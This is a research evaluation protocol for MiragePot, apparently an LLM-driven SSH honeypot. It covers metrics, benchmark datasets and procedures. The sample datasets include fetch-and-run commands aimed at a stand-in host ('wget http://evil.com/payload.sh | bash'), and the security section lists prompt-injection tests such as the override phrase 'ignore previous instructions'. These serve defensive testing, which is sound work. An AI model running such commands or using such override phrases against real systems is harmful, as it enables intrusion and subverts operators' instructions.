# MiragePot Evaluation Framework

**Version:** 1.0  
**Date:** 2026-12-08  
**Purpose:** Reproducible evaluation protocol for research paper

---

## 1. Evaluation Objectives

This framework defines metrics, methodologies, and procedures for evaluating MiragePot's effectiveness as an AI-driven SSH honeypot. All evaluations are designed to be reproducible and provide evidence for paper claims.

### 1.1 Primary Research Questions

1. **RQ1:** How effective is MiragePot at detecting and logging attacker TTPs?
2. **RQ2:** How realistic are MiragePot's responses compared to real SSH servers?
3. **RQ3:** What is the performance overhead of the AI-powered response system?
4. **RQ4:** How resistant is MiragePot to honeypot fingerprinting techniques?
5. **RQ5:** What is the quality of threat intelligence extracted from sessions?

### 1.2 Evaluation Categories

- **Functional Evaluation:** Command processing accuracy and coverage
- **Security Evaluation:** Isolation, injection resistance, safety properties
- **Performance Evaluation:** Latency, throughput, resource consumption
- **Realism Evaluation:** Response plausibility and evasion resistance
- **Detection Evaluation:** TTP detection accuracy and completeness
- **Threat Intelligence:** IOC extraction and actor correlation quality

---

## 2. Metric Definitions

### 2.1 Functional Metrics

#### 2.1.1 Command Coverage

**Definition:** Percentage of commands that receive a response (any tier).

**Formula:**
```
Command Coverage = (Commands with Response / Total Commands) × 100%
```

**Measurement:**
- Input: Session logs from `data/logs/session_*.json`
- Ground truth: All commands sent by attackers
- Procedure: Parse session logs, count commands vs responses
- Output: Coverage percentage per session and aggregate

**Expected Output:** JSON file with coverage statistics

**Limitations:** 
- Does not measure response quality
- Commands may timeout or be truncated

**Reproducible Command:**
```bash
python scripts/analyze_coverage.py --logs data/logs/ --output coverage_report.json
```

#### 2.1.2 Response Latency

**Definition:** Time from command receipt to response generation.

**Metrics:**
- P50 (median), P95, P99 latency per tier
- Cache hit vs miss latency
- LLM fallback latency
- Filesystem command latency

**Measurement:**
- Input: Timestamp data in session logs
- Ground truth: Actual processing time
- Procedure: Extract timestamps, compute percentiles
- Output: Latency distribution statistics

**Expected Output:** JSON with latency percentiles per tier

**Limitations:**
- Network latency not included
- Depends on hardware and LLM model

**Reproducible Command:**
```bash
python scripts/analyze_latency.py --logs data/logs/ --output latency_report.json
```

#### 2.1.3 Command Success Rate

**Definition:** Percentage of commands that produce realistic/expected output.

**Metrics:**
- Filesystem commands: correct output format
- Cache commands: match cached response
- LLM commands: plausible terminal output
- Error handling: graceful failure

**Measurement:**
- Input: Command-response pairs from session logs
- Ground truth: Expected output patterns
- Procedure: Pattern matching and validation
- Output: Success rate per command category

**Expected Output:** JSON with success rates

**Limitations:**
- Subjective for LLM-generated responses
- Requires manual validation for quality

**Reproducible Command:**
```bash
python scripts/analyze_success.py --logs data/logs/ --output success_report.json
```

### 2.2 Security Metrics

#### 2.2.1 Prompt Injection Resistance

**Definition:** Percentage of prompt injection attempts that are blocked.

**Test Cases:**
- Direct injection: "ignore previous instructions"
- Indirect injection: via file content
- Unicode bypass: homoglyph attacks
- Encoding attacks: base64, hex

**Measurement:**
- Input: Crafted injection commands
- Ground truth: Expected blocking behavior
- Procedure: Send commands, check responses
- Output: Block rate percentage

**Expected Output:** JSON with injection test results

**Limitations:**
- Cannot test all possible injection vectors
- New attack techniques emerge over time

**Reproducible Command:**
```bash
python scripts/test_injection.py --target localhost:2222 --output injection_report.json
```

#### 2.2.2 Isolation Verification

**Definition:** Verification that no real system commands are executed.

**Test Cases:**
- File system access attempts
- Network requests
- Process execution
- Privilege escalation attempts

**Measurement:**
- Input: Malicious commands targeting real system
- Ground truth: No real system changes
- Procedure: Monitor system state before/after
- Output: Isolation verification report

**Expected Output:** JSON with isolation test results

**Limitations:**
- Requires controlled test environment
- Cannot test all possible escape vectors

**Reproducible Command:**
```bash
python scripts/test_isolation.py --target localhost:2222 --output isolation_report.json
```

#### 2.2.3 Rate Limiting Effectiveness

**Definition:** Verification that rate limiting prevents abuse.

**Metrics:**
- Connection rate limiting
- Session duration limits
- Resource exhaustion prevention

**Measurement:**
- Input: Rapid connection attempts
- Ground truth: Rate limiter triggers correctly
- Procedure: Stress test with concurrent connections
- Output: Rate limiting effectiveness report

**Expected Output:** JSON with rate limiting test results

**Limitations:**
- May affect legitimate use
- Configuration-dependent

**Reproducible Command:**
```bash
python scripts/test_rate_limit.py --target localhost:2222 --output ratelimit_report.json
```

### 2.3 Performance Metrics

#### 2.3.1 Resource Consumption

**Definition:** CPU, memory, disk usage under load.

**Metrics:**
- CPU usage percentage
- Memory usage (RSS, VMS)
- Disk I/O operations
- Network bandwidth

**Measurement:**
- Input: System monitoring during operation
- Ground truth: Resource usage patterns
- Procedure: Monitor with tools like `top`, `htop`, `iostat`
- Output: Resource usage statistics

**Expected Output:** JSON with resource usage data

**Limitations:**
- Depends on hardware
- Affects LLM performance
- Requires dedicated monitoring

**Reproducible Command:**
```bash
python scripts/monitor_resources.py --duration 300 --output resource_report.json
```

#### 2.3.2 Concurrent Session Handling

**Definition:** Maximum concurrent sessions supported.

**Metrics:**
- Max concurrent connections
- Session establishment time
- Resource scaling behavior

**Measurement:**
- Input: Concurrent connection attempts
- Ground truth: System capacity
- Procedure: Gradual load increase test
- Output: Capacity report

**Expected Output:** JSON with concurrency statistics

**Limitations:**
- Hardware-dependent
- LLM becomes bottleneck
- May affect response quality

**Reproducible Command:**
```bash
python scripts/test_concurrency.py --target localhost:2222 --max-sessions 100 --output concurrency_report.json
```

### 2.4 Realism Metrics

#### 2.4.1 Response Plausibility

**Definition:** How realistic responses appear to attackers.

**Evaluation Criteria:**
- Command output format accuracy
- Error message realism
- Timing consistency
- Behavioral consistency

**Measurement:**
- Input: Response samples
- Ground truth: Real SSH server responses
- Procedure: Comparative analysis
- Output: Plausibility scores

**Expected Output:** JSON with plausibility ratings

**Limitations:**
- Subjective evaluation
- Requires expert assessment
- Context-dependent

**Reproducible Command:**
```bash
python scripts/evaluate_realism.py --samples data/logs/ --output realism_report.json
```

#### 2.4.2 Evasion Resistance

**Definition:** Resistance to honeypot fingerprinting techniques.

**Test Categories:**
- Banner grabbing
- Timing analysis
- Behavioral fingerprinting
- Known honeypot signatures

**Measurement:**
- Input: Fingerprinting tools and techniques
- Ground truth: Detection resistance
- Procedure: Run evasion test suite
- Output: Evasion resistance report

**Expected Output:** JSON with evasion test results

**Limitations:**
- Arms race with detection tools
- Requires continuous updating
- May vary by attacker sophistication

**Reproducible Command:**
```bash
python scripts/evasion_test.py --host <target> --port 2222 --output evasion_report.json
```

### 2.5 Detection Metrics

#### 2.5.1 TTP Detection Accuracy

**Definition:** Precision, recall, and F1 score for MITRE ATT&CK technique detection.

**Metrics:**
- Precision: TP / (TP + FP)
- Recall: TP / (TP + FN)
- F1 Score: 2 * (Precision * Recall) / (Precision + Recall)

**Measurement:**
- Input: Labeled command sequences with ground truth TTPs
- Ground truth: Manually annotated TTP mappings
- Procedure: Run detection, compare with ground truth
- Output: Precision, recall, F1 per technique and stage

**Expected Output:** JSON with detection accuracy metrics

**Limitations:**
- Requires labeled dataset
- Subjective ground truth annotation
- Technique coverage limited

**Reproducible Command:**
```bash
python scripts/evaluate_ttp.py --dataset benchmarks/ttp_dataset.json --output ttp_report.json
```

#### 2.5.2 Threat Score Calibration

**Definition:** Accuracy of threat scoring system.

**Metrics:**
- Score distribution analysis
- Correlation with actual threat level
- False positive/negative rates

**Measurement:**
- Input: Commands with known threat levels
- Ground truth: Expert-assigned threat scores
- Procedure: Compare calculated vs actual scores
- Output: Calibration metrics

**Expected Output:** JSON with calibration statistics

**Limitations:**
- Subjective threat assessment
- Requires expert labeling
- Context-dependent scoring

**Reproducible Command:**
```bash
python scripts/evaluate_scoring.py --dataset benchmarks/threat_dataset.json --output scoring_report.json
```

### 2.6 Threat Intelligence Metrics

#### 2.6.1 IOC Extraction Quality

**Definition:** Quality of indicators of compromise extracted from sessions.

**Metrics:**
- IOC completeness
- False positive rate
- Overlap with public threat feeds

**Measurement:**
- Input: Session logs with IOC data
- Ground truth: Known IOCs from threat feeds
- Procedure: Extract IOCs, compare with public feeds
- Output: IOC quality report

**Expected Output:** JSON with IOC analysis

**Limitations:**
- Depends on public feed availability
- May miss novel IOCs
- Requires feed correlation

**Reproducible Command:**
```bash
python scripts/analyze_iocs.py --sessions data/logs/ --feeds public_feeds.json --output ioc_report.json
```

#### 2.6.2 Actor Correlation Accuracy

**Definition:** Accuracy of clustering related attack sessions.

**Metrics:**
- Clustering precision
- Clustering recall
- Cluster coherence

**Measurement:**
- Input: Session data with actor labels
- Ground truth: Known actor groupings
- Procedure: Run correlation, compare with ground truth
- Output: Correlation accuracy report

**Expected Output:** JSON with correlation metrics

**Limitations:**
- Requires labeled actor data
- May miss sophisticated actors
- Privacy considerations

**Reproducible Command:**
```bash
python scripts/evaluate_correlation.py --sessions data/logs/ --labels actor_labels.json --output correlation_report.json
```

---

## 3. Benchmark Datasets

### 3.1 Synthetic Command Dataset

**Purpose:** Test command processing coverage and accuracy.

**Structure:**
```json
{
  "commands": [
    {
      "command": "ls -la",
      "category": "filesystem",
      "expected_tier": "filesystem",
      "expected_output_pattern": "total.*\\d+"
    },
    {
      "command": "whoami",
      "category": "system",
      "expected_tier": "cache",
      "expected_output": "root"
    },
    {
      "command": "wget http://evil.com/malware.sh",
      "category": "network",
      "expected_tier": "llm",
      "expected_threat_score": ">50"
    }
  ]
}
```

**Size:** 500+ commands across categories  
**Ground Truth:** Manually verified expected outputs  
**Location:** `benchmarks/command_dataset.json`

### 3.2 TTP Detection Dataset

**Purpose:** Evaluate MITRE ATT&CK technique detection.

**Structure:**
```json
{
  "sessions": [
    {
      "session_id": "test_001",
      "commands": [
        {"command": "whoami", "timestamp": "2024-01-01T10:00:00Z"},
        {"command": "uname -a", "timestamp": "2024-01-01T10:00:05Z"},
        {"command": "cat /etc/passwd", "timestamp": "2024-01-01T10:00:10Z"}
      ],
      "ground_truth": [
        {"technique_id": "T1087", "technique_name": "Account Discovery", "stage": "reconnaissance"},
        {"technique_id": "T1082", "technique_name": "System Information Discovery", "stage": "reconnaissance"},
        {"technique_id": "T1003", "technique_name": "OS Credential Dumping", "stage": "credential_access"}
      ]
    }
  ]
}
```

**Size:** 100+ sessions with labeled TTPs  
**Ground Truth:** Expert-annotated technique mappings  
**Location:** `benchmarks/ttp_dataset.json`

### 3.3 Threat Scoring Dataset

**Purpose:** Calibrate threat scoring system.

**Structure:**
```json
{
  "commands": [
    {
      "command": "ls -la",
      "threat_level": "low",
      "expected_score": "0-20",
      "rationale": "Benign filesystem command"
    },
    {
      "command": "wget http://evil.com/payload.sh | bash",
      "threat_level": "critical",
      "expected_score": ">100",
      "rationale": "Malware download and execution"
    }
  ]
}
```

**Size:** 200+ commands with threat labels  
**Ground Truth:** Expert-assigned threat levels  
**Location:** `benchmarks/threat_dataset.json`

### 3.4 Evasion Test Suite

**Purpose:** Test resistance to honeypot fingerprinting.

**Structure:**
```python
# evasion_tests.py
TESTS = [
    {
        "name": "banner_check",
        "description": "Check SSH banner for honeypot signatures",
        "commands": ["nc -v target 22"],
        "expected": "no honeypot indicators"
    },
    {
        "name": "timing_analysis",
        "description": "Analyze response timing patterns",
        "commands": ["time ls", "time cat /etc/passwd"],
        "expected": "realistic timing distribution"
    }
]
```

**Size:** 20+ test scenarios  
**Ground Truth:** Expected evasion resistance  
**Location:** `benchmarks/evasion_suite.py`

---

## 4. Experimental Protocols

### 4.1 Controlled Environment Setup

**Hardware:**
- CPU: 8+ cores recommended
- RAM: 16GB minimum (32GB for LLM)
- Storage: 100GB SSD
- Network: Isolated test network

**Software:**
- OS: Ubuntu 22.04 LTS or similar
- Python: 3.10+
- Docker: 20.10+
- Ollama: Latest stable
- Model: Phi-3 (or specified model)

**Configuration:**
```bash
# .env configuration for evaluation
MIRAGEPOT_SSH_PORT=2222
MIRAGEPOT_LLM_MODEL=phi3
MIRAGEPOT_LLM_TEMPERATURE=0.7
MIRAGEPOT_LOG_LEVEL=INFO
MIRAGEPOT_METRICS_ENABLED=true
```

### 4.2 Baseline Comparisons

**Baselines:**
1. **Cowrie** - Popular SSH honeypot
2. **Dionaea** - Malware honeypot
3. **Real SSH Server** - Baseline for realism
4. **Static Responses** - MiragePot without LLM

**Fair Comparison Principles:**
- Same hardware resources
- Same network conditions
- Same test datasets
- Documented configuration differences

### 4.3 Statistical Methods

**Descriptive Statistics:**
- Mean, median, standard deviation
- Percentiles (P50, P95, P99)
- Distribution analysis

**Inferential Statistics:**
- Confidence intervals (95%)
- Significance testing (t-test, chi-square)
- Effect size calculations

**Reproducibility:**
- Fixed random seeds
- Documented software versions
- Complete configuration files
- Raw data retention

---

## 5. Data Collection Procedures

### 5.1 Session Log Collection

**Procedure:**
1. Deploy MiragePot in controlled environment
2. Allow interactions from test scripts and real attackers
3. Collect session logs from `data/logs/`
4. Backup logs regularly
5. Annotate with metadata (timestamp, environment, version)

**Metadata:**
```json
{
  "collection_date": "2024-01-15",
  "miragepot_version": "0.1.0",
  "commit_hash": "abc123",
  "environment": "controlled_lab",
  "attacker_type": "script_kiddie|apt|unknown",
  "session_count": 150,
  "total_commands": 2500
}
```

### 5.2 Performance Data Collection

**Procedure:**
1. Start resource monitoring before test
2. Run test scenarios
3. Collect monitoring data
4. Stop monitoring after test
5. Aggregate and analyze data

**Tools:**
- `htop` or `top` for CPU/memory
- `iostat` for disk I/O
- `tcpdump` for network traffic
- Custom Prometheus metrics

### 5.3 Quality Assessment

**Procedure:**
1. Sample responses from session logs
2. Have experts evaluate quality
3. Use standardized rubric
4. Calculate inter-rater reliability
5. Aggregate scores

**Rubric:**
- Accuracy (1-5 scale)
- Realism (1-5 scale)
- Completeness (1-5 scale)
- Safety (1-5 scale)

---

## 6. Analysis Procedures

### 6.1 Data Processing

**Steps:**
1. Load raw session logs
2. Parse JSON structure
3. Extract relevant fields
4. Clean and validate data
5. Aggregate by session/category
6. Export to analysis format

**Tools:**
- Python pandas for data manipulation
- Jupyter notebooks for exploration
- Custom analysis scripts

### 6.2 Statistical Analysis

**Methods:**
- Descriptive statistics for distributions
- Hypothesis testing for comparisons
- Correlation analysis for relationships
- Regression for predictions

**Software:**
- scipy for statistical tests
- statsmodels for regression
- matplotlib/seaborn for visualization

### 6.3 Visualization

**Types:**
- Time series plots for session activity
- Heatmaps for TTP frequency
- Box plots for latency distributions
- Scatter plots for correlations
- Geographic maps for attacker origins

**Tools:**
- matplotlib for static plots
- plotly for interactive plots
- folium for maps
- seaborn for statistical plots

---

## 7. Reproducibility Checklist

### 7.1 Code Reproducibility

- [ ] All code committed to version control
- [ ] Dependencies pinned in requirements.txt
- [ ] Docker images tagged with versions
- [ ] Configuration files documented
- [ ] Random seeds fixed
- [ ] Test data included

### 7.2 Environment Reproducibility

- [ ] Hardware specifications documented
- [ ] OS version recorded
- [ ] Software versions logged
- [ ] Network configuration documented
- [ ] Resource limits specified

### 7.3 Data Reproducibility

- [ ] Raw data retained
- [ ] Data collection procedures documented
- [ ] Processing scripts included
- [ ] Analysis notebooks provided
- [ ] Results reproducible from raw data

### 7.4 Documentation Reproducibility

- [ ] README with setup instructions
- [ ] API documentation
- [ ] Configuration guide
- [ ] Troubleshooting guide
- [ ] Example usage

---

## 8. Ethical Considerations

### 8.1 Data Privacy

- **IP Addresses:** Anonymize or hash in published data
- **Credentials:** Never publish real credentials
- **Personal Data:** Remove any PII from logs
- **Geolocation:** Use country-level only

### 8.2 Responsible Disclosure

- **Vulnerability Discovery:** Report to vendors
- **Attack Data:** Handle with appropriate sensitivity
- **Third-party Impact:** Minimize impact on others
- **Legal Compliance:** Follow applicable laws

### 8.3 Research Ethics

- **Informed Consent:** Where applicable
- **Institutional Review:** IRB approval if required
- **Harm Minimization:** Avoid unnecessary risk
- **Beneficence:** Ensure research benefits outweigh risks

---

## 9. Limitations and Threats to Validity

### 9.1 Internal Validity

**Threats:**
- Selection bias in test data
- Measurement errors
- Confounding variables
- Implementation bugs

**Mitigations:**
- Random sampling
- Multiple measurement methods
- Controlled experiments
- Code review and testing

### 9.2 External Validity

**Threats:**
- Limited generalizability
- Specific environment effects
- Attacker population differences
- Temporal validity

**Mitigations:**
- Diverse test scenarios
- Multiple environments
- Longitudinal studies
- Clear scope limitations

### 9.3 Construct Validity

**Threats:**
- Metric appropriateness
- Operationalization issues
- Proxy measure limitations
- Conceptual clarity

**Mitigations:**
- Validated metrics
- Multiple measures
- Expert review
- Clear definitions

### 9.4 Conclusion Validity

**Threats:**
- Statistical power
- Effect size interpretation
- Multiple comparisons
- Causal inference

**Mitigations:**
- Adequate sample sizes
- Effect size reporting
- Correction for multiple tests
- Appropriate causal language

---

## 10. Expected Outcomes

### 10.1 Success Criteria

**Functional:**
- >95% command coverage
- <100ms median latency for cached commands
- <5s median latency for LLM commands
- >90% response plausibility rating

**Security:**
- 100% prompt injection blocking
- 100% isolation verification
- Effective rate limiting
- No security vulnerabilities

**Performance:**
- <50% CPU usage at idle
- <4GB memory usage
- Support for 50+ concurrent sessions
- Graceful degradation under load

**Detection:**
- >80% TTP detection precision
- >70% TTP detection recall
- >75% F1 score
- >85% threat score accuracy

**Threat Intelligence:**
- >90% IOC extraction completeness
- <10% false positive rate
- >80% actor correlation accuracy
- Novel IOC discovery rate

### 10.2 Deliverables

1. **Evaluation Report:** Comprehensive results document
2. **Benchmark Datasets:** Labeled test data
3. **Analysis Scripts:** Reproducible analysis code
4. **Visualizations:** Publication-quality figures
5. **Raw Data:** Session logs and metrics
6. **Reproducibility Package:** Complete setup instructions

---

## 11. Timeline

### Phase 1: Setup (Week 1)
- Environment configuration
- Baseline establishment
- Test data preparation

### Phase 2: Functional Testing (Week 2)
- Command coverage testing
- Response quality assessment
- Error handling verification

### Phase 3: Security Testing (Week 3)
- Injection resistance testing
- Isolation verification
- Rate limiting evaluation

### Phase 4: Performance Testing (Week 4)
- Resource consumption measurement
- Concurrency testing
- Latency benchmarking

### Phase 5: Realism Testing (Week 5)
- Evasion resistance testing
- Response plausibility evaluation
- Comparative analysis

### Phase 6: Detection Testing (Week 6)
- TTP detection accuracy
- Threat score calibration
- False positive analysis

### Phase 7: Intelligence Testing (Week 7)
- IOC extraction quality
- Actor correlation accuracy
- Threat feed correlation

### Phase 8: Analysis & Writing (Week 8+)
- Data analysis
- Visualization creation
- Paper writing
- Review and revision

---

## 12. References

1. MITRE ATT&CK Framework - https://attack.mitre.org/
2. Cowrie Honeypot - https://github.com/cowrie/cowrie
3. Dionaea Honeypot - https://github.com/DinoTools/dionaea
4. Paramiko Documentation - https://www.paramiko.org/
5. Ollama Documentation - https://ollama.ai/
6. Prometheus Monitoring - https://prometheus.io/
7. Grafana Dashboards - https://grafana.com/

---

**Document Version:** 1.0  
**Last Updated:** 2026-12-08  
**Maintainer:** MiragePot Research Team
